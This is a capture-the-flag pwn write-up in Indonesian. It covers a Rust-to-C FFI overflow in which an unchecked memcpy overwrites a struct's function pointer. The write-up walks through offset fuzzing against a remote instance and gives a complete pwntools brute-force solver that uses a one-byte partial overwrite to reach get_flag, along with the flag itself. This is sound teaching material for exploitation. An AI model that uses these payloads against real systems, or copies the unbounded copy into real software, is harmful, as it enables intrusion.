# Write-up — Between Two Worlds

| | |
|---|---|
| **Event** | HOLOGY 9 Quals |
| **Kategori** | Pwn |
| **Author** | off5e7 |
| **Poin** | 136 (dynamic scoring) |
| **Flag** | `HOLOGY9{b3tw33n_C_n_Rust_7678900}` |

> Heard the new hype from those rust folks...

Target remote `38.147.122.175:<port>`. Port publiknya berubah tiap kali instance dibuat ulang — saat soal dikerjakan `33756`, saat diverifikasi ulang `33808`. Sesuaikan `PORT` di `brute.py` sebelum menjalankan.

---

## Ringkasan

Bug-nya ada di batas kepercayaan antara Rust dan C. Sisi Rust terlihat aman, tapi begitu pointer struct `Card` dilempar lewat FFI ke fungsi C yang `memcpy` tanpa bounds check, seluruh jaminan Rust gugur. Yang ketimpa adalah sebuah **function pointer** di dalam struct, dan fungsi `get_flag` sudah tersedia di binary dengan signature yang cocok.

Yang bikin soal ini tidak sekadar "timpa pointer": **binary remote tidak diberikan**, jadi alamat `get_flag` tidak diketahui. Jalan keluarnya bukan menebak alamat, tapi **partial overwrite 1 byte** — cukup mengganti byte terendah pointer lalu brute 256 kemungkinan.

## Berkas yang diberikan

```
Between_Two_Worlds.tar.gz
├── src/main.rs
├── src/notes.c
├── Dockerfile
├── docker-compose.yml
└── flag.txt
```

Binary `safenotes` sendiri tidak disertakan. Cara build-nya ada di `Dockerfile`:

```dockerfile
FROM rust:1-slim-bookworm AS build
RUN gcc -O1 -fno-stack-protector -c src/notes.c -o notes.o \
    && ar rcs libnotes.a notes.o \
    && rustc -O -C link-args=-no-pie -L . -l static=notes -o safenotes src/main.rs
...
CMD ["socat", "-T60", "TCP-LISTEN:1111,reuseaddr,fork", "EXEC:./safenotes,stderr"]
```

Tiga hal yang langsung relevan: **`-no-pie`** (alamat statis, tidak kena ASLR), **`-fno-stack-protector`** (tanpa canary), dan libnotes di-link sebagai **static archive**.

---

## 1. Analisis bug

### 1.1 Layout struct

`src/notes.c`:

```c
typedef struct Card {
    char      msg[64];                          // offset  0..63
    uint64_t  view_count;                       // offset 64..71
    void    (*formatter)(struct Card *);        // offset 72..79   <- function pointer
} Card;

void init_card(Card *card) {
    memset(card->msg, 0, sizeof(card->msg));
    card->view_count = 0;
    card->formatter  = default_formatter;
}

void load_card(Card *card, const uint8_t *src, size_t len) {
    memcpy(card->msg, src, len);                // <- tanpa bounds check
}

void render_card(Card *card) {
    card->formatter(card);                      // <- pointer yang sudah ditimpa dipanggil
}

void get_flag(Card *card) {                     // <- target
    (void)card;
    char buf[128];
    FILE *f = fopen("flag.txt", "r");
    ...
}
```

Tidak ada padding karena `uint64_t` dan pointer sudah selaras 8 byte. Total struct 80 byte.

```
+-----------------------------------+------------+-----------+
|  msg[64]                          | view_count | formatter |
+-----------------------------------+------------+-----------+
 0                                  64           72          80
```

### 1.2 Sisi Rust

`src/main.rs`:

```rust
const MAX_NOTE: usize = 256;                    // <- jauh lebih besar dari msg[64]

let mut note = Vec::with_capacity(MAX_NOTE);
io::stdin().take(MAX_NOTE as u64).read_to_end(&mut note)...;
let len = note.len().min(MAX_NOTE);

let mut card = MaybeUninit::<Card>::uninit();
unsafe {
    init_card(card.as_mut_ptr());
    let card = &mut *card.as_mut_ptr();
    load_card(card, note.as_ptr(), len);        // <- overflow di sini
    render_card(card);                          // <- function pointer dipanggil
}
```

`Vec::with_capacity(256)` dan `read_to_end` memang aman menurut Rust. Tapi `len` yang sampai 256 itu diserahkan mentah-mentah ke `memcpy` di sisi C, dengan tujuan buffer yang cuma 64 byte. Inilah inti judulnya — bug-nya tidak ada di salah satu bahasa, melainkan di **jembatan antara keduanya**.

### 1.3 Kenapa tidak perlu ROP

`render_card` memanggil `card->formatter(card)`. Signature `get_flag` adalah `void(*)(Card*)`, persis sama. Dan karena konvensi pemanggilan meletakkan argumen pertama di `rdi`, `get_flag` otomatis menerima `rdi = card_ptr` — walaupun dia mengabaikannya. Jadi cukup menimpa satu pointer, tanpa gadget, tanpa ROP chain.

---

## 2. Jalan buntu: reproducible build

Pertanyaan pertama yang muncul: binary remote tidak ada, jadi dari mana alamat `get_flag`?

Ide yang masuk akal adalah **membangun ulang via Docker**. Karena `-no-pie`, alamat `.text` tetap; satu-satunya sumber variasi adalah versi toolchain, dan itu dipin oleh `Dockerfile`. Kalau build-nya deterministik, alamat hasil build lokal = alamat di remote.

Sebelum itu, satu kekhawatiran perlu dijawab dulu: **apakah `get_flag` ikut ter-link?** Fungsi itu tidak pernah dipanggil dari mana pun, jadi berpotensi dibuang linker. Ternyata aman, karena granularitas penarikan dari static archive adalah **per object file**, bukan per fungsi. `notes.c` menghasilkan satu `notes.o`, jadi begitu linker menarik `init_card`, seluruh isi `notes.o` ikut — termasuk `get_flag`. Terbukti:

```
$ nm safenotes | grep -E 'get_flag|default_formatter|render_card|load_card'
0000000000212181 T default_formatter
000000000021221d T get_flag
00000000002122bf T load_card
00000000002122cd T render_card
```

```
RELRO       : Full RELRO
Stack Canary: No Canary Found
NX          : enabled
PIE         : Disabled
Symbols     : not stripped
```

Tapi asumsi reproducible-nya **salah**. Baris pertama Dockerfile:

```dockerfile
FROM rust:1-slim-bookworm
```

`rust:1` itu **tag mengambang**, bukan digest. Image remote dibangun entah kapan dengan rustc versi tertentu; rebuild sekarang menarik rustc yang lebih baru, menghasilkan layout binary yang berbeda.

Dibuktikan langsung dengan mengirim alamat hasil build lokal:

```bash
python3 -c "
from pwn import *
io = remote('38.147.122.175', 33756); io.recv(timeout=2)
io.send(b'A'*64 + p64(0) + p64(0x21221d))
io.shutdown('send')
import time; time.sleep(2); print(repr(io.recvall(timeout=8)))
"
```

Hasilnya `b''` — koneksi ditutup tanpa keluaran sama sekali. Segfault. Alamat lokal tidak berlaku di remote.

---

## 3. Memetakan offset lewat fuzzing bertahap

Sebelum pindah strategi, offset-nya dipastikan dulu satu per satu langsung ke remote.

### Tes 1 — 1 byte (baseline)

```bash
python3 -c "
from pwn import *
io = remote('38.147.122.175', 33756); io.recv(timeout=2)
io.send(b'X'); io.shutdown('send')
import time; time.sleep(1); print(io.recvall(timeout=5).decode())
"
```

```
+----------------------------------------------------------------+
| X                                                              |
+----------------------------------------------------------------+
| views: 1                                                       |
+----------------------------------------------------------------+
```

`default_formatter` jalan normal, `view_count` = 1 hasil increment.

### Tes 2 — 64 byte (tepat di batas `msg`)

Banner berisi 64 huruf `A`, `views: 1`. Masih aman, belum ada yang meluber.

### Tes 3 — 65 byte

```
io.send(b'A'*64 + b'\x01')
```

```
| views: 2 |
```

Seharusnya `1`. Yang terjadi: `0x01` dari byte ke-65 + `1` dari increment. Berarti **byte ke-65 mendarat di byte terendah `view_count`** — offset 64 terkonfirmasi.

### Tes 4 — 72 byte (timpa penuh `view_count`)

```
io.send(b'A'*64 + p64(0x4141424243434444))
```

```
| views: 4702112338315265093 |
```

`4702112338315265093` = `0x4141424243434444`. Kontrol penuh atas `view_count`, dan `formatter` masih utuh sehingga keluaran tetap normal.

### Tes 5 — 73 byte (satu byte masuk ke `formatter`)

```
io.send(b'A'*64 + p64(0) + b'\x42')
```

Keluaran: `b''`. Segfault. Pointer `formatter` jadi tidak valid dan `render_card` crash — **offset 72 terkonfirmasi**, sekaligus bukti pointer-nya memang dipanggil.

---

## 4. Partial overwrite 1 byte

Di sinilah `-no-pie` berbalik merugikan pembuat soal.

Setelah `init_card`, `formatter` sudah berisi alamat `default_formatter` yang **valid**. `default_formatter` dan `get_flag` sama-sama berada di `.text` binary yang sama, berjarak beberapa ratus byte saja — artinya 7 byte tertinggi alamat mereka identik, hanya byte terendah yang berbeda.

Kalau payload dihentikan tepat di 73 byte, yang tertimpa **hanya byte terendah**. Tujuh byte sisanya tetap berisi nilai asli dari `default_formatter` yang sudah ditulis `init_card`. Jadi alamat absolut `get_flag` tidak perlu diketahui sama sekali — cukup brute `0x00`–`0xff`, 256 percobaan.

Satu godaan yang sebaiknya dihindari: memvalidasi dulu apakah byte tertinggi `get_flag` dan `default_formatter` sama **di build lokal**. Itu menyesatkan, karena build lokal memakai rustc versi berbeda sehingga jarak antar fungsinya belum tentu mewakili remote. Kalau di build lokal kebetulan beda page, kesimpulannya jadi "trik ini tidak akan jalan" padahal di remote jalan. Brute 256 itu murah — lebih masuk akal langsung dicoba.

### Solver

Ada di [`brute.py`](brute.py), satu folder dengan write-up ini:

```python
#!/usr/bin/env python3
"""
Between Two Worlds - brute force low byte of Card.formatter
No-PIE binary -> default_formatter dan get_flag ada di page/text yang sama,
jadi cuma perlu overwrite byte terendah pointer (offset 72), sisanya (high bytes)
tetep utuh dari default_formatter yang udah di-set init_card.

Payload: 64 'A' (msg) + 8 byte 0 (view_count) + 1 byte guess (low byte formatter) = 73 byte
"""

from pwn import remote, context
import sys

HOST = "38.147.122.175"   # instance Between Two Worlds
PORT = 33808             # ganti kalau instance dibuat ulang

FLAG_MARKER = b"HOLOG"  # ganti sesuai format flag chall ini kalau beda
TIMEOUT = 2             # detik, buat recvall nunggu output sebelum nyerah

context.log_level = "error"  # biar output bersih, ganti "info" kalau mau debug pwntools


def try_byte(guess: int) -> bytes:
    payload = b"A" * 64          # msg[64]
    payload += b"\x00" * 8       # view_count, isi bebas
    payload += bytes([guess])    # low byte formatter pointer

    io = remote(HOST, PORT)
    try:
        io.send(payload)
        io.shutdown("send")
        data = io.recvall(timeout=TIMEOUT)
    finally:
        io.close()
    return data


def main():
    for guess in range(256):
        sys.stdout.write(f"\r[*] trying low byte 0x{guess:02x} ...".ljust(50))
        sys.stdout.flush()

        try:
            data = try_byte(guess)
        except Exception as e:
            print(f"\n[!] connection error at 0x{guess:02x}: {e}")
            continue

        if FLAG_MARKER in data:
            print(f"\n[+] FOUND at low byte 0x{guess:02x} !")
            print(data.decode(errors="replace"))
            return

        # opsional: kalau mau lihat semua output non-kosong buat debug
        # if data:
        #     print(f"\n[?] 0x{guess:02x} -> {data!r}")

    print("\n[-] gak ketemu di 256 byte. cek lagi asumsi page/high-byte-nya,")
    print("    atau default_formatter & get_flag ternyata beda page.")


if __name__ == "__main__":
    main()
```

Dua baris yang wajib disesuaikan: `HOST` dan `PORT`. Kalau keduanya masih placeholder bawaan, seluruh 256 percobaan gagal di resolusi DNS dan tidak pernah menyentuh server — gejalanya `Could not resolve hostname` berulang 256 kali, bukan exploit yang rusak.

Detail kecil tapi penting: deteksi keberhasilan memakai `recvall` + timeout, **bukan** `recvuntil` yang ketat. Percobaan yang gagal menghasilkan segfault dengan keluaran `b''` kosong, dan `recvuntil` akan menggantung di situ.

### Hasil

![Brute force menemukan byte 0xbb dan flag keluar](image.png)

```
[+] FOUND at low byte 0xbb !
==================== SafeNotes v1.0 ====================
 Memory-safe notes, powered by Rust. Native rendering by
 libnotes (C). Paste your note and press Ctrl-D.
========================================================
HOLOGY9{b3tw33n_C_n_Rust_7678900}
```

Payload final cuma 73 byte:

```
b'A'*64 + p64(0) + b'\xbb'
```

---

## Flag

```
HOLOGY9{b3tw33n_C_n_Rust_7678900}
```
